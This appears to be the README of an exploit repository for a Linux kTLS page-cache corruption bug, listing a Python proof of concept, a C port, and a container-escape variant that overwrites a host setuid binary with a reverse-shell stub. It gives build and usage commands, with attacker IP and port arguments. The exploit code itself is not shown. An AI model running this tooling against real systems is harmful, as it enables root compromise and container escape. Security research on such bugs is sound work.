# DirtyWrap

Page-cache corruption via the Linux kTLS software send path (`sk_msg_clone()`
copy-cursor bug). C port of the original `DirtyWrap.py`, plus a container-escape
variant.

## Files

| File | What it is |
|---|---|
| `DirtyWrap.py` | Original Python proof of concept |
| `DirtyWrap.c` | Direct C port, static binary |
| `DirtyWrapDocker.c` | Container variant: corrupts a host-owned setuid binary and injects a reverse-shell stub |

## Build

GitHub Actions (`.github/workflows/build.yml`) builds both statically and uploads
them as the `dirtywrap-static-binaries` artifact on every push/PR.

Locally:

```sh
gcc -static -O2 -Wall -Wextra -pthread -o DirtyWrap DirtyWrap.c
gcc -static -O2 -Wall -Wextra -pthread -o DirtyWrapDocker DirtyWrapDocker.c
```

## Usage

```sh
./DirtyWrap
./DirtyWrapDocker [host_setuid_binary] [attacker_ip] [attacker_port]
```

Defaults for the Docker variant: `/host/usr/bin/su`, `127.0.0.1`, `4444`.

For authorized testing only. The corruption is not persisted to disk — drop
caches or ordinary eviction restores the original file.
